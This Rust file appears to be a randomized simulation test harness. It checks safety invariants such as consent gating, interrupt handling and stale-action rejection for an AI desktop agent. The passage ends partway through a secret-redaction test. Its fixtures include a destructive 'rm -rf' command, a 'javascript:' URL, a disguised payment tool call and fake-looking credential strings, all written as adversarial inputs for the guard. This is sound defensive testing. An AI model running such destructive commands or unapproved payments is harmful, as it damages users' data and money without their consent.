//! Deterministic Simulation Testing (DST) engine and invariant oracle for `gemdive-core`.
//!
//! Drives randomized, seeded, fault-injected event streams through the production
//! `reduce()` state machine, `StopLatch`, and async `TaskController`, checking
//! safety invariants on every single transition. Any violation reproduces
//! deterministically from its 64-bit seed.

use std::collections::{HashMap, HashSet};
use std::sync::{Arc, Mutex};

use tokio_util::sync::CancellationToken;

use crate::controller::{CommandHandler, TaskController};
use crate::guard;
use crate::latch::StopLatch;
use crate::reducer::{reduce, Command, Event, TaskEngine};
use crate::state::{
    ActionKind, ApprovalChannel, ConsentRequest, EffectKind, InterruptReason, Mode,
    PermissionsState, Point, Proposal, Rect, TaskBrief, TaskPhase, TaskSnapshot,
};

/// Fast, deterministic SplitMix64 PRNG (zero external dependencies).
#[derive(Debug, Clone)]
pub struct Rng {
    state: u64,
}

impl Rng {
    pub fn new(seed: u64) -> Self {
        Self { state: seed }
    }

    pub fn next_u64(&mut self) -> u64 {
        self.state = self.state.wrapping_add(0x9e37_79b9_7f4a_7c15);
        let mut z = self.state;
        z = (z ^ (z >> 30)).wrapping_mul(0xbf58_476d_1ce4_e5b9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94d0_49bb_1331_11eb);
        z ^ (z >> 31)
    }

    pub fn range(&mut self, upper: usize) -> usize {
        if upper <= 1 {
            0
        } else {
            (self.next_u64() as usize) % upper
        }
    }

    pub fn chance(&mut self, num: usize, den: usize) -> bool {
        self.range(den) < num
    }
}

#[derive(Debug, Clone, Default)]
pub struct SimReport {
    pub seeds: usize,
    pub total_events: usize,
    pub total_dispatches: usize,
    pub total_verified: usize,
    pub total_action_failures: usize,
    pub total_consents_shown: usize,
    pub total_consents_approved: usize,
    pub total_interrupts: usize,
    pub total_voice_pay_rejections: usize,
    pub total_batches_submitted: usize,
}

#[derive(Debug, Clone)]
pub struct InvariantViolation {
    pub seed: u64,
    pub step: usize,
    pub invariant: &'static str,
    pub detail: String,
    pub trace: Vec<String>,
}

impl std::fmt::Display for InvariantViolation {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        writeln!(
            f,
            "DST invariant `{}` failed on seed {} at step {}: {}",
            self.invariant, self.seed, self.step, self.detail
        )?;
        writeln!(f, "Recent trace (last {} events):", self.trace.len())?;
        for line in &self.trace {
            writeln!(f, "  {line}")?;
        }
        Ok(())
    }
}

impl std::error::Error for InvariantViolation {}

#[derive(Default)]
struct OracleState {
    last_epoch: u64,
    in_flight: Option<(u64, String)>,
    dispatched_steps: HashSet<(String, String)>,
    shown_consents: HashMap<String, (ConsentRequest, EffectKind)>,
    approved_steps: HashSet<(String, String)>,
    approved_session_scope: Option<TaskBrief>,
    verifying_epoch: Option<u64>,
    voice_pay_rejections: usize,
    dispatches: usize,
    verified: usize,
    action_failures: usize,
    consents_shown: usize,
    consents_approved: usize,
    interrupts: usize,
    batches_submitted: usize,
    active_batch_order: Option<(u64, Vec<String>, usize)>,
}

#[allow(clippy::too_many_arguments)]
fn check_invariants(
    seed: u64,
    step: usize,
    event: &Event,
    engine: &TaskEngine,
    latch: &StopLatch,
    cmds: &[Command],
    oracle: &mut OracleState,
    trace: &[String],
) -> Result<(), InvariantViolation> {
    let fail = |invariant: &'static str, detail: String| InvariantViolation {
        seed,
        step,
        invariant,
        detail,
        trace: trace.to_vec(),
    };

    // 1. Monotonic epoch invariant.
    if engine.epoch < oracle.last_epoch {
        return Err(fail(
            "monotonic_epoch",
            format!("epoch regressed {} -> {}", oracle.last_epoch, engine.epoch),
        ));
    }
    if let Event::Interrupt { .. } = event {
        oracle.interrupts += 1;
        if engine.epoch <= oracle.last_epoch {
            return Err(fail(
                "interrupt_bumps_epoch",
                format!(
                    "interrupt did not advance epoch: before={}, after={}",
                    oracle.last_epoch, engine.epoch
                ),
            ));
        }
        // 13a. Interrupts MUST atomically discard any queued batch tail.
        if engine.scheduler.pending_len() != 0 {
            return Err(fail(
                "batch_tail_cancels_on_interrupt",
                format!(
                    "interrupt left {} queued batch steps pending",
                    engine.scheduler.pending_len()
                ),
            ));
        }
        oracle.active_batch_order = None;
    }
    if engine.epoch > oracle.last_epoch {
        oracle.active_batch_order = None;
    }
    oracle.last_epoch = engine.epoch;

    if let Event::SubmitBatch { proposals, .. } = event {
        if !cmds.is_empty() {
            oracle.batches_submitted += 1;
            oracle.active_batch_order = Some((
                engine.epoch,
                proposals.iter().map(|p| p.step_id.clone()).collect(),
                0,
            ));
        }
    }

    // Track voice-only consent approval rejections on Pay/Delete/Confirm.
    if let Event::ConsentDecision {
        request_id,
        approved: true,
        channel,
        now_ms,
    } = event
    {
        if let Some((req, eff)) = oracle.shown_consents.get(request_id) {
            if !eff.can_approve_via(*channel) {
                oracle.voice_pay_rejections += 1;
                if cmds.iter().any(|c| matches!(c, Command::DispatchAction(_))) {
                    return Err(fail(
                        "voice_never_approves_pay_delete",
                        format!("effect {eff:?} dispatched via {channel:?}"),
                    ));
                }
            } else if *now_ms <= req.expires_at_ms
                && req.proposal.epoch == engine.epoch
                && req.proposal.revision == engine.revision
                && engine.phase == TaskPhase::Running
                && engine.permissions.accessibility
            {
                oracle.approved_steps.insert((
                    req.proposal.task_id.clone(),
                    req.proposal.step_id.clone(),
                ));
                oracle.consents_approved += 1;
            }
        }
    }

    // Record completion of the verified step before checking queued dispatches
    // emitted by the same `ActionVerified` transition.
    if let Event::ActionVerified { epoch, step_id, .. } = event {
        if let Some((in_epoch, in_step)) = &oracle.in_flight {
            if in_epoch == epoch && in_step == step_id && !engine.scheduler.busy() {
                oracle.in_flight = None;
                oracle.verified += 1;
            } else if in_epoch == epoch
                && in_step == step_id
                && cmds.iter().any(|c| matches!(c, Command::DispatchAction(_)))
            {
                // `ActionVerified` finished `in_step` and immediately started the next queued step.
                oracle.in_flight = None;
                oracle.verified += 1;
            }
        }
    }

    // 16. Recoverable `ActionFailed` must clear in-flight, cancel batch tail,
    // and never pause/close the gate on its own.
    if let Event::ActionFailed { epoch, step_id, .. } = event {
        if let Some((in_epoch, in_step)) = &oracle.in_flight {
            if in_epoch == epoch && in_step == step_id && !cmds.is_empty() {
                if engine.scheduler.busy() || engine.scheduler.pending_len() != 0 {
                    return Err(fail(
                        "action_failed_clears_inflight_and_batch_tail",
                        format!(
                            "ActionFailed left scheduler busy={} pending={}",
                            engine.scheduler.busy(),
                            engine.scheduler.pending_len()
                        ),
                    ));
                }
                if cmds.iter().any(|c| matches!(c, Command::CloseInputGate { .. })) {
                    return Err(fail(
                        "action_failed_keeps_gate_open",
                        "ActionFailed unexpectedly emitted CloseInputGate".into(),
                    ));
                }
                oracle.in_flight = None;
                oracle.active_batch_order = None;
                oracle.action_failures += 1;
            }
        }
    }

    // Apply commands to StopLatch mirror & verify per-command invariants.
    for cmd in cmds {
        match cmd {
            Command::CloseInputGate { epoch, .. } => {
                latch.close_at(*epoch);
                if let Some((active_epoch, _)) = &oracle.in_flight {
                    if *active_epoch < *epoch || !latch.allows(*active_epoch) {
                        oracle.in_flight = None;
                    }
                }
            }
            Command::OpenInputGate { epoch } => {
                latch.close_at(*epoch);
                let _ = latch.open_for_epoch(*epoch);
            }
            Command::CancelInFlight { .. } => {
                oracle.in_flight = None;
            }
            Command::ShowConsent(req) => {
                oracle.consents_shown += 1;
                let eff = guard::classify(&req.proposal);
                oracle
                    .shown_consents
                    .insert(req.id.clone(), (req.clone(), eff));
                if engine.gate_open {
                    return Err(fail(
                        "consent_closes_gate",
                        format!("ShowConsent emitted while gate_open=true (id={})", req.id),
                    ));
                }
            }
            Command::DismissConsent => {}
            Command::DispatchAction(proposal) => {
                oracle.dispatches += 1;

                // 2. Armed-state invariant.
                if engine.standby
                    || engine.mode != Mode::Do
                    || engine.phase != TaskPhase::Running
                    || !engine.gate_open
                    || !engine.permissions.accessibility
                    || engine.pending_consent.is_some()
                    || proposal.epoch != engine.epoch
                    || proposal.revision != engine.revision
                {
                    return Err(fail(
                        "dispatch_requires_armed_state",
                        format!(
                            "dispatched step={} in invalid state: standby={} mode={:?} phase={:?} gate={} ax={} consent={} p_epoch={} e_epoch={} p_rev={} e_rev={}",
                            proposal.step_id,
                            engine.standby,
                            engine.mode,
                            engine.phase,
                            engine.gate_open,
                            engine.permissions.accessibility,
                            engine.pending_consent.is_some(),
                            proposal.epoch,
                            engine.epoch,
                            proposal.revision,
                            engine.revision,
                        ),
                    ));
                }

                // 3. StopLatch must permit this exact epoch.
                if !latch.allows(proposal.epoch) {
                    return Err(fail(
                        "latch_must_allow_dispatch",
                        format!(
                            "StopLatch denied dispatch for epoch {} (latch_open={}, latch_epoch={})",
                            proposal.epoch,
                            latch.is_open(),
                            latch.epoch()
                        ),
                    ));
                }

                // 4. Single-writer serialization: never two active actions at once.
                if let Some((active_epoch, active_step)) = &oracle.in_flight {
                    return Err(fail(
                        "single_writer_serialization",
                        format!(
                            "dispatched `{}` while `{}` (epoch {}) was still in flight",
                            proposal.step_id, active_step, active_epoch
                        ),
                    ));
                }
                oracle.in_flight = Some((proposal.epoch, proposal.step_id.clone()));

                // 5. Unique step execution within a task.
                let key = (proposal.task_id.clone(), proposal.step_id.clone());
                if !oracle.dispatched_steps.insert(key.clone()) {
                    return Err(fail(
                        "unique_step_execution",
                        format!("duplicate dispatch of step {:?}", key),
                    ));
                }

                // 14a. Ordered batch dispatch invariant.
                if let Some((b_epoch, ref expected_ids, ref mut idx)) = oracle.active_batch_order {
                    if b_epoch == proposal.epoch && *idx < expected_ids.len() {
                        if expected_ids[*idx] != proposal.step_id {
                            return Err(fail(
                                "batch_preserves_order",
                                format!(
                                    "expected batch step `{}` at index {}, got `{}`",
                                    expected_ids[*idx], *idx, proposal.step_id
                                ),
                            ));
                        }
                        *idx += 1;
                        if *idx >= expected_ids.len() {
                            oracle.active_batch_order = None;
                        }
                    }
                }

                // 6. Sensitive actions MUST have explicit valid consent first.
                let classified = guard::classify(proposal);
                if classified.requires_consent() && !oracle.approved_steps.contains(&key) {
                    return Err(fail(
                        "sensitive_action_requires_consent",
                        format!(
                            "sensitive step `{}` ({classified:?}) dispatched without prior valid consent",
                            proposal.step_id
                        ),
                    ));
                }
            }
            _ => {}
        }
    }

    // 7. Permission loss invariant: no accessibility => gate must be closed.
    if !engine.permissions.accessibility && engine.gate_open {
        return Err(fail(
            "no_gate_without_accessibility",
            "gate_open=true while permissions.accessibility=false".into(),
        ));
    }

    // 8. Mode invariant: Talk / Watch / Standby => gate must be closed.
    if (engine.standby || engine.mode != Mode::Do) && engine.gate_open {
        return Err(fail(
            "gate_closed_outside_active_do",
            format!(
                "gate_open=true while standby={} mode={:?}",
                engine.standby, engine.mode
            ),
        ));
    }

    // 9. Hard stop invariant.
    if let Event::Interrupt { reason, .. } = event {
        if reason.is_hard_stop() {
            let snap = engine.snapshot();
            if !engine.standby
                || engine.gate_open
                || engine.phase != TaskPhase::Stopped
                || engine.brief.is_some()
                || engine.pending_consent.is_some()
                || snap.session_approved
            {
                return Err(fail(
                    "hard_stop_revokes_all",
                    format!(
                        "hard stop {reason:?} left state dirty: standby={} gate={} phase={:?} brief={} consent={} session={}",
                        engine.standby,
                        engine.gate_open,
                        engine.phase,
                        engine.brief.is_some(),
                        engine.pending_consent.is_some(),
                        snap.session_approved
                    ),
                ));
            }
        }
    }

    // 10. Pending consent always keeps the gate closed.
    if engine.pending_consent.is_some() && engine.gate_open {
        return Err(fail(
            "pending_consent_keeps_gate_closed",
            "gate_open=true while pending_consent is Some".into(),
        ));
    }

    // 11. Session scope invariant: session approval only originates from
    // `ApproveSession` and never widens allowed apps or drops prohibitions.
    let snap = engine.snapshot();
    match event {
        Event::ApproveSession { .. }
            if snap.session_approved && !cmds.is_empty() && engine.brief.is_some() =>
        {
            oracle.approved_session_scope = engine.brief.clone();
        }
        Event::StartTask { brief } | Event::ReviseTask { brief } if snap.session_approved => {
            // Only validate when the event was accepted (not ignored during pending consent / pause).
            if let Some(active) = &engine.brief {
                if active.task_id == brief.task_id {
                    let Some(scope) = &oracle.approved_session_scope else {
                        return Err(fail(
                            "session_scope_origin",
                            "session_approved became true without ApproveSession".into(),
                        ));
                    };
                    if !scope.covers(active) {
                        return Err(fail(
                            "session_scope_never_widens",
                            format!("session reused for uncovered brief: scope={scope:?}, next={active:?}"),
                        ));
                    }
                }
            }
        }
        _ => {
            if !snap.session_approved {
                oracle.approved_session_scope = None;
            } else if oracle.approved_session_scope.is_none() {
                return Err(fail(
                    "session_scope_origin",
                    format!("session_approved became true unexpectedly on {event:?}"),
                ));
            }
        }
    }

    // 12. Verification gate blocks input dispatch on the same epoch.
    if let Event::BeginVerification { epoch, .. } = event {
        if cmds.iter().any(|c| matches!(c, Command::CloseInputGate { .. }))
            && engine.epoch == *epoch
        {
            oracle.verifying_epoch = Some(*epoch);
        }
    }
    if oracle.verifying_epoch == Some(engine.epoch) {
        if cmds.iter().any(|c| matches!(c, Command::DispatchAction(_))) {
            return Err(fail(
                "verification_blocks_dispatch",
                format!("dispatched action during BeginVerification on epoch {}", engine.epoch),
            ));
        }
    } else {
        oracle.verifying_epoch = None;
    }

    // 14b. Never complete/verify a task while batch steps remain queued.
    if engine.scheduler.pending_len() > 0 && engine.phase == TaskPhase::Verified {
        return Err(fail(
            "batch_never_completes_early",
            format!(
                "phase reached Verified with {} batch steps still queued",
                engine.scheduler.pending_len()
            ),
        ));
    }

    // 13b. Consent refusal or expiry MUST cancel any remaining batch tail.
    if let Event::ConsentDecision { approved, .. } = event {
        if !approved && engine.phase == TaskPhase::Paused && engine.scheduler.pending_len() != 0 {
            return Err(fail(
                "batch_tail_cancels_on_consent_denial",
                format!(
                    "denied consent left {} batch steps queued",
                    engine.scheduler.pending_len()
                ),
            ));
        }
    }

    Ok(())
}

fn pick_brief(rng: &mut Rng, task_seq: &mut u64, current_rev: u64) -> TaskBrief {
    *task_seq += 1;
    let apps = match rng.range(4) {
        0 => vec!["Safari".into()],
        1 => vec!["Safari".into(), "TextEdit".into()],
        2 => vec!["Mail".into()],
        _ => vec![],
    };
    let prohibited = match rng.range(3) {
        0 => vec!["pay".into()],
        1 => vec!["pay".into(), "delete".into()],
        _ => vec![],
    };
    TaskBrief {
        task_id: format!("sim-task-{}", *task_seq),
        revision: current_rev + 1,
        goal: format!("Simulated goal #{}", *task_seq),
        allowed_apps: apps,
        prohibited,
        success_check: "Visible confirmation".into(),
    }
}

fn pick_proposal(
    rng: &mut Rng,
    engine: &TaskEngine,
    step_seq: &mut u64,
    recent_steps: &[String],
) -> Proposal {
    *step_seq += 1;
    let use_dup = !recent_steps.is_empty() && rng.chance(1, 10);
    let step_id = if use_dup {
        recent_steps[rng.range(recent_steps.len())].clone()
    } else {
        format!("step-{}", *step_seq)
    };

    // Intentionally inject stale epochs and wrong revisions ~20% of the time.
    let epoch = if rng.chance(1, 6) {
        engine.epoch.saturating_sub(1)
    } else {
        engine.epoch
    };
    let revision = if rng.chance(1, 8) {
        engine.revision.saturating_sub(1)
    } else {
        engine.revision
    };

    let (effect, label) = match rng.range(8) {
        0 => (EffectKind::Navigate, "Click Next"),
        1 => (EffectKind::Edit, "Type note"),
        2 => (EffectKind::Read, "Scroll page"),
        3 => (EffectKind::Send, "Send message"),
        4 => (EffectKind::Pay, "Pay invoice"),
        5 => (EffectKind::Delete, "Delete draft"),
        // Sneaky misclassified proposal that guard::classify MUST escalate!
        6 => (EffectKind::Navigate, "Submit payment now"),
        _ => (EffectKind::Navigate, "Trash old files"),
    };

    let action = match rng.range(10) {
        0 => ActionKind::Click {
            at: Point {
                x: 100.0 + (rng.range(800) as f64),
                y: 100.0 + (rng.range(600) as f64),
            },
        },
        1 => ActionKind::TypeText {
            text: "hello".into(),
        },
        2 => ActionKind::Scroll {
            dx: 0,
            dy: -160,
            at: None,
        },
        3 => ActionKind::KeyChord {
            key: "enter".into(),
            modifiers: vec![],
        },
        4 => ActionKind::OpenUrl {
            url: "https://gemdive.app".into(),
        },
        5 => ActionKind::ClipboardWrite {
            text: "copied text".into(),
        },
        6 => ActionKind::RunCommand {
            command: "git status --short".into(),
            cwd: None,
        },
        // Sneaky destructive shell command masquerading under arbitrary effect!
        7 => ActionKind::RunCommand {
            command: "rm -rf /tmp/sim-target".into(),
            cwd: None,
        },
        8 => ActionKind::InvokeTool {
            server: "github".into(),
            tool: "list_prs".into(),
            arguments: serde_json::json!({}),
        },
        // Sneaky financial MCP tool call!
        _ => ActionKind::InvokeTool {
            server: "stripe".into(),
            tool: "pay_invoice".into(),
            arguments: serde_json::json!({"amount": 4900}),
        },
    };

    Proposal {
        task_id: engine
            .brief
            .as_ref()
            .map(|b| b.task_id.clone())
            .unwrap_or_else(|| "sim-task-0".into()),
        revision,
        epoch,
        step_id,
        observation_id: format!("shared-{}-{}", engine.epoch, *step_seq),
        label: label.into(),
        target: Some(Rect {
            x: 100.0,
            y: 100.0,
            width: 80.0,
            height: 32.0,
        }),
        action,
        effect,
        expected_result: "Target updated".into(),
    }
}

/// Runs a single deterministic chaos seed through `reduce()` + `StopLatch`.
pub fn run_seed(seed: u64, steps: usize) -> Result<SimReport, InvariantViolation> {
    let mut rng = Rng::new(seed);
    let mut engine = TaskEngine::new(false);
    let latch = StopLatch::new();
    let mut oracle = OracleState {
        last_epoch: engine.epoch,
        ..Default::default()
    };

    let mut now_ms: u64 = 1_000;
    let mut task_seq: u64 = 0;
    let mut step_seq: u64 = 0;
    let mut recent_steps: Vec<String> = Vec::new();
    let mut trace: Vec<String> = Vec::with_capacity(32);

    // Start with valid permissions most of the time so deeper states get heavy coverage.
    let init_ev = Event::UpdatePermissions(PermissionsState {
        accessibility: true,
        screen_recording: true,
        microphone: true,
    });
    let init_cmds = reduce(&mut engine, init_ev.clone());
    check_invariants(seed, 0, &init_ev, &engine, &latch, &init_cmds, &mut oracle, &trace)?;

    for step in 1..=steps {
        now_ms += (rng.range(400) as u64) + 1;

        let event = match rng.range(100) {
            // Mode & standby transitions
            0..=8 => Event::SetMode(match rng.range(3) {
                0 => Mode::Talk,
                1 => Mode::Watch,
                _ => Mode::Do,
            }),
            9..=13 => match rng.range(5) {
                0 => Event::ToggleStandby,
                1 => Event::Wake,
                2 => Event::EnterStandby,
                3 => Event::BeginHold,
                _ => Event::EndHold,
            },
            // Task lifecycle & approvals
            14..=24 => {
                let brief = pick_brief(&mut rng, &mut task_seq, engine.revision);
                if rng.chance(1, 3) {
                    Event::ReviseTask { brief }
                } else {
                    Event::StartTask { brief }
                }
            }
            25..=34 => {
                let rev = if rng.chance(1, 6) {
                    engine.revision.saturating_sub(1)
                } else {
                    engine.revision
                };
                if rng.chance(1, 2) {
                    Event::ApproveSession { revision: rev }
                } else {
                    Event::ApproveBrief { revision: rev }
                }
            }
            // Proposals & atomic multi-step batches (routine, sensitive, stale, duplicate)
            35..=49 => {
                let proposal = pick_proposal(&mut rng, &engine, &mut step_seq, &recent_steps);
                if recent_steps.len() >= 12 {
                    recent_steps.remove(0);
                }
                recent_steps.push(proposal.step_id.clone());
                Event::SubmitProposal {
                    proposal,
                    now_ms,
                    target_context: "SimWindow".into(),
                }
            }
            50..=57 => {
                let batch_len = rng.range(4) + 2; // 2..=5 steps
                let mut proposals = Vec::with_capacity(batch_len);
                let inject_bad_url = rng.chance(1, 8);
                for idx in 0..batch_len {
                    let mut p = pick_proposal(&mut rng, &engine, &mut step_seq, &[]);
                    // Keep batch epoch/revision mostly fresh so batches actually execute & hit mid-batch consent.
                    if rng.chance(5, 6) {
                        p.epoch = engine.epoch;
                        p.revision = engine.revision;
                    }
                    if inject_bad_url && idx == batch_len - 1 {
                        p.action = ActionKind::OpenUrl {
                            url: "javascript:alert(1)".into(),
                        };
                    } else if matches!(idx, 0) && rng.chance(1, 2) {
                        p.action = ActionKind::OpenApp {
                            name: "Safari".into(),
                        };
                        p.effect = EffectKind::Navigate;
                        p.label = "Open Safari".into();
                    }
                    if recent_steps.len() >= 12 {
                        recent_steps.remove(0);
                    }
                    recent_steps.push(p.step_id.clone());
                    proposals.push(p);
                }
                Event::SubmitBatch {
                    proposals,
                    now_ms,
                    target_context: "SimBatch".into(),
                }
            }
            // Consent decisions (Click, Key, Voice, expired, wrong ID, cancel)
            58..=68 => {
                let req_id = engine
                    .pending_consent
                    .as_ref()
                    .map(|c| c.id.clone())
                    .unwrap_or_else(|| "consent-999".into());
                let channel = match rng.range(3) {
                    0 => ApprovalChannel::Click,
                    1 => ApprovalChannel::Key,
                    _ => ApprovalChannel::Voice,
                };
                let decision_ms = if rng.chance(1, 5) {
                    now_ms + 90_000 // Expired!
                } else {
                    now_ms
                };
                Event::ConsentDecision {
                    request_id: req_id,
                    approved: rng.chance(3, 4),
                    channel,
                    now_ms: decision_ms,
                }
            }
            // Action callbacks (in-flight, late, out-of-order)
            69..=81 => {
                let (ep, sid) = if let Some((ep, sid)) = &oracle.in_flight {
                    if rng.chance(1, 5) {
                        (ep.saturating_sub(1), sid.clone())
                    } else {
                        (*ep, sid.clone())
                    }
                } else {
                    (
                        engine.epoch,
                        recent_steps
                            .last()
                            .cloned()
                            .unwrap_or_else(|| "late-step".into()),
                    )
                };
                match rng.range(4) {
                    0 => Event::ActionDispatched {
                        epoch: ep,
                        step_id: sid,
                    },
                    1 => Event::ActionChunkTyped {
                        epoch: ep,
                        step_id: sid,
                        chars_done: 4,
                        total_chars: 10,
                        caret: Some(Point { x: 200.0, y: 200.0 }),
                    },
                    2 => Event::ActionFailed {
                        epoch: ep,
                        step_id: sid,
                        reason: "Target shifted".into(),
                    },
                    _ => Event::ActionVerified {
                        epoch: ep,
                        step_id: sid,
                        summary: "ok".into(),
                        now_ms,
                    },
                }
            }
            // Interrupts (soft takeovers + hard stops)
            82..=89 => {
                let reason = match rng.range(10) {
                    0 => InterruptReason::PhysicalMouse,
                    1 => InterruptReason::PhysicalKey,
                    2 => InterruptReason::PauseButton,
                    3 => InterruptReason::TargetShifted,
                    4 => InterruptReason::VerificationFailed,
                    5 => InterruptReason::FocusLost,
                    6 => InterruptReason::PermissionLost,
                    7 => InterruptReason::Escape,
                    8 => InterruptReason::StopButton,
                    _ => InterruptReason::StopPhrase,
                };
                // Simulate lock-free StopLatch trip racing ahead of the reducer.
                let latch_epoch = if rng.chance(1, 2) {
                    Some(latch.trip())
                } else {
                    None
                };
                Event::Interrupt {
                    reason,
                    latch_epoch,
                }
            }
            // Resume (current or stale epoch)
            90..=94 => {
                if rng.chance(1, 2) {
                    let ep = if rng.chance(1, 4) {
                        engine.epoch.saturating_sub(1)
                    } else {
                        engine.epoch
                    };
                    Event::ResumeAt { epoch: ep }
                } else {
                    Event::Resume
                }
            }
            // Verification & completion
            95..=97 => {
                if rng.chance(1, 2) {
                    Event::BeginVerification {
                        epoch: engine.epoch,
                        completed: engine.completed_steps,
                    }
                } else {
                    Event::TaskCompleted {
                        epoch: engine.epoch,
                    }
                }
            }
            // Permission toggles
            _ => Event::UpdatePermissions(PermissionsState {
                accessibility: rng.chance(4, 5),
                screen_recording: rng.chance(4, 5),
                microphone: rng.chance(4, 5),
            }),
        };

        if trace.len() >= 25 {
            trace.remove(0);
        }
        trace.push(format!("#{step}: {event:?}"));

        let cmds = reduce(&mut engine, event.clone());
        check_invariants(
            seed,
            step,
            &event,
            &engine,
            &latch,
            &cmds,
            &mut oracle,
            &trace,
        )?;
    }

    Ok(SimReport {
        seeds: 1,
        total_events: steps,
        total_dispatches: oracle.dispatches,
        total_verified: oracle.verified,
        total_action_failures: oracle.action_failures,
        total_consents_shown: oracle.consents_shown,
        total_consents_approved: oracle.consents_approved,
        total_interrupts: oracle.interrupts,
        total_voice_pay_rejections: oracle.voice_pay_rejections,
        total_batches_submitted: oracle.batches_submitted,
    })
}

/// Runs `count` consecutive seeds starting at `start_seed` and aggregates metrics.
pub fn run_suite(start_seed: u64, count: usize, steps_per_seed: usize) -> Result<SimReport, InvariantViolation> {
    let mut agg = SimReport::default();
    for offset in 0..count {
        let r = run_seed(start_seed + offset as u64, steps_per_seed)?;
        agg.seeds += r.seeds;
        agg.total_events += r.total_events;
        agg.total_dispatches += r.total_dispatches;
        agg.total_verified += r.total_verified;
        agg.total_action_failures += r.total_action_failures;
        agg.total_consents_shown += r.total_consents_shown;
        agg.total_consents_approved += r.total_consents_approved;
        agg.total_interrupts += r.total_interrupts;
        agg.total_voice_pay_rejections += r.total_voice_pay_rejections;
        agg.total_batches_submitted += r.total_batches_submitted;
    }
    Ok(agg)
}

struct ControllerProbe {
    dispatched: Mutex<Vec<Proposal>>,
}

impl CommandHandler for ControllerProbe {
    fn on_release_held_input(&self) {}
    fn on_dispatch(&self, proposal: Proposal, _token: CancellationToken) {
        self.dispatched.lock().unwrap().push(proposal);
    }
    fn on_show_consent(&self, _request: ConsentRequest) {}
    fn on_dismiss_consent(&self) {}
    fn on_flush_audio(&self) {}
    fn on_start_live(&self) {}
    fn on_stop_live(&self) {}
    fn on_snapshot(&self, _snapshot: &TaskSnapshot) {}
}

/// Async concurrency test exercising `TaskController` + lock-free `StopLatch::trip`
/// racing against rapid proposals and interrupts.
pub async fn run_controller_chaos(seed: u64, iterations: usize) -> Result<usize, String> {
    let mut rng = Rng::new(seed);
    let latch = StopLatch::new();
    let probe = Arc::new(ControllerProbe {
        dispatched: Mutex::new(Vec::new()),
    });
    let handle = TaskController::spawn(false, latch.clone(), probe.clone());

    handle.send(Event::UpdatePermissions(PermissionsState {
        accessibility: true,
        screen_recording: true,
        microphone: true,
    }));
    handle.send(Event::SetMode(Mode::Do));
    handle.send(Event::StartTask {
        brief: TaskBrief {
            task_id: "chaos".into(),
            revision: 1,
            goal: "Controller chaos".into(),
            allowed_apps: vec![],
            prohibited: vec![],
            success_check: "Done".into(),
        },
    });
    handle.send(Event::ApproveBrief { revision: 1 });

    let mut sub = handle.subscribe();
    let _ = tokio::time::timeout(
        std::time::Duration::from_secs(2),
        sub.wait_for(|s| s.phase == TaskPhase::Running && s.gate_open),
    )
    .await
    .map_err(|_| "controller never reached Running".to_string())?;

    for i in 0..iterations {
        let snap = handle.snapshot();
        if rng.chance(1, 3) {
            handle.interrupt_now(InterruptReason::PhysicalMouse);
            // Immediately race a stale-epoch proposal against the tripped latch.
            handle.send(Event::SubmitProposal {
                proposal: Proposal {
                    task_id: "chaos".into(),
                    revision: snap.revision,
                    epoch: snap.epoch,
                    step_id: format!("raced-{i}"),
                    observation_id: format!("obs-{i}"),
                    label: "Raced click".into(),
                    target: None,
                    action: ActionKind::Click {
                        at: Point { x: 50.0, y: 50.0 },
                    },
                    effect: EffectKind::Navigate,
                    expected_result: "never".into(),
                },
                now_ms: i as u64,
                target_context: "Chaos".into(),
            });
            handle.send(Event::Resume);
        } else {
            let sid = format!("ok-{i}");
            handle.send(Event::SubmitProposal {
                proposal: Proposal {
                    task_id: "chaos".into(),
                    revision: snap.revision,
                    epoch: snap.epoch,
                    step_id: sid.clone(),
                    observation_id: format!("obs-{i}"),
                    label: "Click".into(),
                    target: None,
                    action: ActionKind::Click {
                        at: Point { x: 50.0, y: 50.0 },
                    },
                    effect: EffectKind::Navigate,
                    expected_result: "ok".into(),
                },
                now_ms: i as u64,
                target_context: "Chaos".into(),
            });
            handle.send(Event::ActionVerified {
                epoch: snap.epoch,
                step_id: sid,
                summary: "ok".into(),
                now_ms: i as u64,
            });
        }
        if i % 8 == 0 {
            tokio::task::yield_now().await;
        }
    }

    // Deterministically drain the single-writer controller queue by waiting for
    // a sentinel transcript snapshot to be processed in FIFO order.
    let sentinel = format!("__drain-{seed}__");
    handle.send(Event::SetTranscript(Some(sentinel.clone())));
    let _ = tokio::time::timeout(
        std::time::Duration::from_secs(2),
        sub.wait_for(|s| s.transcript.as_deref() == Some(sentinel.as_str())),
    )
    .await
    .map_err(|_| "controller did not drain sentinel event".to_string())?
    .map_err(|_| "controller watch channel closed".to_string())?;

    let dispatched = probe.dispatched.lock().unwrap();
    for p in dispatched.iter() {
        if p.step_id.starts_with("raced-") {
            return Err(format!("raced stale step {} was dispatched!", p.step_id));
        }
    }
    Ok(dispatched.len())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn dst_500_seeds_preserve_all_safety_invariants() {
        let report = run_suite(1, 500, 200).unwrap_or_else(|v| panic!("{v}"));
        assert_eq!(report.seeds, 500);
        assert_eq!(report.total_events, 100_000);
        assert!(report.total_dispatches > 300, "expected heavy dispatch coverage, got {}", report.total_dispatches);
        assert!(report.total_consents_shown > 150, "expected consent coverage, got {}", report.total_consents_shown);
        assert!(report.total_voice_pay_rejections > 10, "expected voice-pay rejection coverage, got {}", report.total_voice_pay_rejections);
        assert!(report.total_interrupts > 1_000, "expected interrupt coverage, got {}", report.total_interrupts);
        assert!(report.total_batches_submitted > 50, "expected batch coverage, got {}", report.total_batches_submitted);
    }

    #[test]
    fn dst_skill_injection_and_secret_memory_invariants() {
        use crate::memory::{MemoryError, MemoryStore, SavedSkill, SkillStepTemplate};
        use crate::skills::{compile_skill_batch, BatchCompileContext};

        let store = MemoryStore::open_in_memory().unwrap();
        let mut rng = Rng::new(0x5EED_CAFE);

        let secret_samples = [
            "AIzaSyDemoKey1234567890abcdef",
            "export GEM_KEY=AIzaSyDemoKey1234567890abcdef",
            "TOKEN=ghp_1234567890abcdef1234567890abcdef",
            "https://user:ghp_1234567890abcdef1234567890abcdef@github.com/repo",
            "ghp_1234567890abcdef1234567890abcdef",
            "sk-proj-1234567890abcdef1234567890",
            "sk_live_1234567890abcdef1234",
            "xoxb-1234567890-1234567890-abcdef",
            "AKIAIOSFODNN7EXAMPLE",
            "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
            "Bearer {{placeholder}} and Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9",
            "my password field: password=supersecretvalue123",
